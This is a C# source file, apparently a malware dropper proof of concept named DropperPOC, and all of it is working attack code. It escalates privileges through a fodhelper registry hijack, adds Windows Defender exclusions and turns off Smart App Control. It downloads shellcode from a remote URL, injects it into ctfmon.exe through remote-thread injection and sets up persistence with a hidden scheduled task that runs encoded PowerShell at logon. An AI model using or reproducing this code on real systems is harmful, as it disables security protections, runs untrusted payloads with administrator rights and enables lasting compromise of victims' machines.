using System;
using System.Diagnostics;
using System.IO;
using System.Security.Principal;
using System.Text;
using System.Threading;
using Microsoft.Win32;
using System.Net.Http;
using System.Runtime.InteropServices;
using System.Reflection;
// line 119 for the download link
// line 120 and 152 for file path
// line 241 for executable name

namespace DropperPOC
{
	internal class Program
	{
		public static void Main()
		{
			// open notepad if it is not already open
			bool programisRunning = Process.GetProcessesByName("notepad").Length > 0;

			if (!programisRunning)
			{
                Process.Start(new ProcessStartInfo
                {
                    FileName = "notepad.exe",
                    UseShellExecute = true,
                });
			}

			// check if registry key MyApp exists
			var checkMyAppKey = new Process
			{
				StartInfo = new ProcessStartInfo
				{
					FileName = "reg.exe",
					Arguments = @"query ""HKCU\Software\Classes\System\MyApp""",
					UseShellExecute = false,
					CreateNoWindow = true,
					RedirectStandardOutput = true,
					RedirectStandardError = true
				}
			};

			checkMyAppKey.Start();
			checkMyAppKey.WaitForExit();

			if (checkMyAppKey.ExitCode == 0) // if key exists
			{
				Console.WriteLine("Key exists");
				// exits here it has no reason to do anything
			}
			else
			{
				Console.WriteLine("Key does not exist");

				#pragma warning disable CA1416 // validate platform compatibility

				// check if running as admin
				if (new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator)) // has admin privileges
				{
					Console.WriteLine("Script has admin");

					// opens event handle
					EventWaitHandle signal = EventWaitHandle.OpenExisting(
						"Global\\MyScript_FodhelperSync"
					);

					signal.Set();

					void RunReg(string arguments)
					{
						Process.Start(new ProcessStartInfo
						{
							FileName = "reg.exe",
							Arguments = arguments,
							UseShellExecute = true,
							Verb = "runas",
							CreateNoWindow = true
						})?.WaitForExit();
					}

					Console.WriteLine("Adding defender exclusions and turning off smart app control");

					// defender exclusions
					RunReg(@"add ""HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Paths"" /v ""C:\Windows\System32\config\systemprofile"" /d 0 /f /reg:64");

					// disabling app control (not needed necessarily but just there for edge cases)
					RunReg(@"add HKLM\SYSTEM\CurrentControlSet\Control\CI\Policy /v VerifiedAndReputablePolicyState /t REG_DWORD /d 0 /f");

					// in theory you could disable some lesser smartscreen functions. Unnecesary.
					// RunReg(@"add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer /v SmartScreenEnabled /t REG_SZ /d Off /f");
					// RunReg(@"add HKLM\SOFTWARE\Policies\Microsoft\Windows\System /v EnableSmartScreen /t REG_DWORD /d 0 /f");
					// RunReg(@"add HKLM\SOFTWARE\Policies\Microsoft\Edge /v SmartScreenEnabled /t REG_DWORD /d 0 /f");

					// taking ownership of systemprofile
					// this is the manual command: takeown /F 'C:\Windows\System32\config\systemprofile' /R /D Y
					string givePermissions =
						"& takeown /F 'C:\\Windows\\System32\\config\\systemprofile' /R /D Y; " +
						"& icacls 'C:\\Windows\\System32\\config\\systemprofile' /grant Administrators:F /T";

					Process.Start(new ProcessStartInfo
					{
						FileName = "powershell.exe",
						Arguments = $"-NoProfile -ExecutionPolicy Bypass -Command \"{givePermissions}\"",
						UseShellExecute = false,
						CreateNoWindow = true,
						RedirectStandardOutput = true,
						RedirectStandardError = true
					});

					// download file off of any webpage to act as the payload. In this case github.
					var client = new HttpClient();

					Console.WriteLine("Downloading and writing files");

					var url1 = "https://raw.githubusercontent.com/XXX/XXX/main/shellcode.sgn";
					var path1 = @"C:\Windows\System32\config\systemprofile\shellcode.sgn";
					var bytes1 = client.GetByteArrayAsync(url1).GetAwaiter().GetResult();
					File.WriteAllBytes(path1, bytes1);

					// the shellcode injection script which injects into ctfmon.exe (Collaborative Translation Framework Monitor) (windows process)
					string injectionScript =
					@"$code = @'
using System;
using System.Runtime.InteropServices;
public class Win32Remote {
    [DllImport(""kernel32.dll"", SetLastError = true)] public static extern IntPtr OpenProcess(uint access, bool inherit, uint pid);
    [DllImport(""kernel32.dll"", SetLastError = true)] public static extern IntPtr VirtualAllocEx(IntPtr hProc, IntPtr addr, IntPtr size, uint allocType, uint protect);
    [DllImport(""kernel32.dll"", SetLastError = true)] public static extern bool WriteProcessMemory(IntPtr hProc, IntPtr addr, byte[] buf, IntPtr size, IntPtr written);
    [DllImport(""kernel32.dll"", SetLastError = true)] public static extern IntPtr CreateRemoteThread(IntPtr hProc, IntPtr attr, IntPtr stackSize, IntPtr startAddr, IntPtr param, uint flags, IntPtr threadId);
    [DllImport(""kernel32.dll"", SetLastError = true)] public static extern uint WaitForSingleObject(IntPtr handle, uint ms);
}
'@

Add-Type -TypeDefinition $code -ErrorAction Stop

while ($true) {
    $procs = Get-Process -Name ""ctfmon"" -ErrorAction SilentlyContinue
    if ($procs.Count -eq 0) { break }
    $procs | Stop-Process -Force
    Start-Sleep -Milliseconds 100
}

Start-Process ""ctfmon.exe"" -Verb RunAs -WindowStyle Hidden

$procName = ""ctfmon""
$targetPid = (Get-Process -Name $procName)[0].Id

$sc = [IO.File]::ReadAllBytes(""C:\Windows\System32\config\systemprofile\shellcode.sgn"")

$size = [IntPtr]$sc.Length

$h = [Win32Remote]::OpenProcess(0x1F0FFF, $false, $targetPid)

$addr = [Win32Remote]::VirtualAllocEx($h, [IntPtr]::Zero, $size, 0x3000, 0x40)

[Win32Remote]::WriteProcessMemory($h, $addr, $sc, $size, [IntPtr]::Zero)

$th = [Win32Remote]::CreateRemoteThread($h, [IntPtr]::Zero, [IntPtr]::Zero, $addr, [IntPtr]::Zero, 0, [IntPtr]::Zero)

[Win32Remote]::WaitForSingleObject($th, [uint32]::MaxValue)
";

					string encodedInjectionScript = Convert.ToBase64String(Encoding.Unicode.GetBytes(injectionScript));

					// have the script get added to task scheduler (persistence)

					string taskScheduScript = @"
$action = New-ScheduledTaskAction -Execute 'conhost.exe' -Argument '--headless powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand " + encodedInjectionScript + @"'

$trigger = New-ScheduledTaskTrigger -AtLogOn

$principal = New-ScheduledTaskPrincipal -UserId $env:USERNAME -RunLevel Highest

$settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -Hidden -DisallowDemandStart

Register-ScheduledTask -TaskName 'ExampleInjectionTask' `
    -Action $action `
    -Trigger $trigger `
    -Principal $principal `
    -Settings $settings `
    -Force
";

					Console.WriteLine("Injecting and adding persistence");

					Process.Start(new ProcessStartInfo
					{
						FileName = "powershell.exe",
						Arguments = "-NoProfile -ExecutionPolicy Bypass -EncodedCommand " +
							Convert.ToBase64String(Encoding.Unicode.GetBytes(taskScheduScript)),
						UseShellExecute = false,
						CreateNoWindow = true
					});

					// inject the shellcode into the now-admin ctfmon process
					Process.Start(new ProcessStartInfo
					{
						FileName = "powershell.exe",
						Arguments = "-NoProfile -ExecutionPolicy Bypass -EncodedCommand " + encodedInjectionScript,
						UseShellExecute = false,
						CreateNoWindow = true,
						RedirectStandardOutput = true,
						RedirectStandardError = true
					});

					Console.WriteLine("Resetting permissions from systemprofile");

					string resetPermsIcacls =
						// Removing permission
						"& icacls 'C:\\Windows\\System32\\config\\systemprofile' /reset /T /C; " +
						"& icacls 'C:\\Windows\\System32\\config\\systemprofile' /inheritance:r /T /C; " +
						"& icacls 'C:\\Windows\\System32\\config\\systemprofile' /grant SYSTEM:F /T /C; " +
						"& icacls 'C:\\Windows\\System32\\config\\systemprofile' /setowner SYSTEM /T /C; " +
						"& icacls 'C:\\Windows\\System32\\config\\systemprofile' /deny 'Authenticated Users:(F)' /C;";

					Process.Start(new ProcessStartInfo
					{
						FileName = "powershell.exe",
						Arguments = $"-NoProfile -ExecutionPolicy Bypass -Command \"{resetPermsIcacls}\"",
						UseShellExecute = false,
						CreateNoWindow = true,
						RedirectStandardOutput = true,
						RedirectStandardError = true
					});

				}
				else // does not have admin privileges
				{
					Console.WriteLine("Script not admin");

					const int maxAttempts = 3;
					for (int attempt = 1; attempt <= maxAttempts; attempt++) // create registry keys
					{
						Console.WriteLine($"Attempt {attempt} of {maxAttempts} making regkeys...");

						// add registry key for UWP hijack
						string filePath = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "DropperPOC.exe");
						Process.Start(new ProcessStartInfo
						{
							FileName = "reg.exe",
							Arguments = "add \"HKCU\\Software\\Classes\\.pwn\\Shell\\Open\\command\" /ve /d \"Scriptrunner.exe -appvscript \\\""
										+ filePath + "\\\"\" /f",
							UseShellExecute = false,
							CreateNoWindow = true,
							RedirectStandardOutput = true,
							RedirectStandardError = true
						});

						Process.Start(new ProcessStartInfo
						{
							FileName = "reg.exe",
							Arguments = "add \"HKCU\\Software\\Classes\\ms-settings\\CurVer\" /ve /d \".pwn\" /f",
							UseShellExecute = false,
							CreateNoWindow = true,
							RedirectStandardOutput = true,
							RedirectStandardError = true
						});

						bool valid = false;
						var stopwatch1 = Stopwatch.StartNew();

						while (stopwatch1.ElapsedMilliseconds < 2000)
						{
							bool key2Valid = false;

							// pwn shell command exists
							var p1 = new Process
							{
								StartInfo = new ProcessStartInfo
								{
									FileName = "reg.exe",
									Arguments = @"query ""HKCU\Software\Classes\.pwn\Shell\Open\command""",
									UseShellExecute = false,
									RedirectStandardOutput = true,
									RedirectStandardError = true,
									CreateNoWindow = true
								}
							};

							p1.Start();
							p1.WaitForExit();

							bool key1Exists = p1.ExitCode == 0;

							// ms-settings CurVer must equal ".pwn"
							var p2 = new Process
							{
								StartInfo = new ProcessStartInfo
								{
									FileName = "reg.exe",
									Arguments = @"query ""HKCU\Software\Classes\ms-settings\CurVer"" /ve",
									UseShellExecute = false,
									RedirectStandardOutput = true,
									RedirectStandardError = true,
									CreateNoWindow = true
								}
							};

							p2.Start();
							string outputString = p2.StandardOutput.ReadToEnd();
							p2.WaitForExit();

							if (p2.ExitCode == 0)
							{
								// check if value contains ".pwn"
								key2Valid = outputString.Contains(".pwn", StringComparison.OrdinalIgnoreCase);
							}

							if (key1Exists && key2Valid)
							{
								valid = true;
								break;
							}

							Thread.Sleep(100);
						}

						stopwatch1.Stop();
						if (valid)
						{
							Console.WriteLine("Both registry keys exist after " + stopwatch1.ElapsedMilliseconds + "ms");
							break; // exit attempt loop if keys are valid
						}
						else
						{
							Console.WriteLine("registry keys missing or incorrect values");
							if (attempt < maxAttempts)
							{
								Console.WriteLine("waiting until next regkey attempt...");
								Thread.Sleep(5000); // wait before next attempt
							}
							else
							{
								Console.WriteLine("creating regkeys didnt work...");
							}
						}

					}

					// open the event handle
					EventWaitHandle waitHandle = new EventWaitHandle(
						false,
						EventResetMode.AutoReset,
						"Global\\MyScript_FodhelperSync"
					);

					for (int attempt = 1; attempt <= maxAttempts; attempt++)
					{
						var stopwatch2 = Stopwatch.StartNew();
						Console.WriteLine($"Attempt {attempt} of {maxAttempts} opening fodhelper...");

						// start fodhelper.exe
						Process.Start(new ProcessStartInfo
						{
							FileName = "fodhelper.exe",
							UseShellExecute = true,
						});

						bool adminInstance = waitHandle.WaitOne(10000);
						stopwatch2.Stop();

						if (adminInstance)
						{
							Console.WriteLine("Fodhelper opened after " + stopwatch2.ElapsedMilliseconds + "ms");


							// add registry key for MyApp to allow the script to detect if it has been run before
							Process.Start(new ProcessStartInfo
							{
								FileName = "reg.exe",
								Arguments = @"add ""HKCU\Software\Classes\System\MyApp"" /f",
								UseShellExecute = false,
								CreateNoWindow = true,
								RedirectStandardOutput = true,
								RedirectStandardError = true
							});

							Console.WriteLine("Made MyApp key");

							// removal of MyApp key for testing
							Thread.Sleep(200);
							Process.Start(new ProcessStartInfo
							{
								FileName = "reg.exe",
								Arguments = @"delete ""HKCU\Software\Classes\System\MyApp"" /f",
								UseShellExecute = false,
								CreateNoWindow = true,
								RedirectStandardOutput = true,
								RedirectStandardError = true
							});

							Console.WriteLine("Removed MyApp key for testing");

							break; // exit attempt loop if signal received
						}
						else
						{
							Console.WriteLine("No signal received (timeout after 10s)");
							if (attempt < maxAttempts)
							{
								Console.WriteLine("waiting before next fodhelper attempt...");
								Thread.Sleep(5000); // wait before next attempt
							}
							else
							{
								Console.WriteLine("opening fodhelper didnt work...");
							}
						}
					}


					for (int attempt = 1; attempt <= maxAttempts; attempt++) // delete registry keys
					{
						Console.WriteLine($"Attempt {attempt} of {maxAttempts} deleting regkeys...");

						Process.Start(new ProcessStartInfo
						{
							FileName = "reg.exe",
							Arguments = "delete \"HKCU\\Software\\Classes\\.pwn\" /f",
							UseShellExecute = false,
							CreateNoWindow = true,
							RedirectStandardOutput = true,
							RedirectStandardError = true
						});

						Process.Start(new ProcessStartInfo
						{
							FileName = "reg.exe",
							Arguments = "delete \"HKCU\\Software\\Classes\\ms-settings\\CurVer\" /f",
							UseShellExecute = false,
							CreateNoWindow = true,
							RedirectStandardOutput = true,
							RedirectStandardError = true
						});

						// check if removed
						bool allRemoved = false;
						var stopwatch3 = Stopwatch.StartNew();

						while (stopwatch3.ElapsedMilliseconds < 2000)
						{

							// check key 1
							var p1 = new Process
							{
								StartInfo = new ProcessStartInfo
								{
									FileName = "reg.exe",
									Arguments = @"query ""HKCU\Software\Classes\.pwn""",
									UseShellExecute = false,
									RedirectStandardOutput = true,
									RedirectStandardError = true,
									CreateNoWindow = true
								}
							};

							p1.Start();
							p1.WaitForExit();
							bool key1Exists = p1.ExitCode == 0;

							// check key 2
							var p2 = new Process
							{
								StartInfo = new ProcessStartInfo
								{
									FileName = "reg.exe",
									Arguments = @"query ""HKCU\Software\Classes\ms-settings\CurVer""",
									UseShellExecute = false,
									RedirectStandardOutput = true,
									RedirectStandardError = true,
									CreateNoWindow = true
								}
							};

							p2.Start();
							p2.WaitForExit();
							bool key2Exists = p2.ExitCode == 0;

							if (!key1Exists && !key2Exists)
							{
								allRemoved = true;
								break;
							}

							Thread.Sleep(100);
						}

						stopwatch3.Stop();

						if (allRemoved)
						{
							Console.WriteLine("Both registry keys removed after " + stopwatch3.ElapsedMilliseconds + "ms");
							break; // exit attempt loop if keys removed
						}
						else
						{
							Console.WriteLine("Registry keys still exist (timeout)");
							if (attempt < maxAttempts)
							{
								Console.WriteLine("Waiting before next attempt...");
								Thread.Sleep(3000); // wait before next attempt
							}
							else
							{
								Console.WriteLine("deleting regkeys didnt work...");
							}
						}
					}
				}
#pragma warning restore CA1416 // validate platform compatibility
				Thread.Sleep(50);
			}
			
		for (int i = 8; i >= 0; i--)
		{
			Console.Write($"\rExiting in {i}... ");
			Thread.Sleep(1000);
		}

		Console.WriteLine();
		}

	}

}
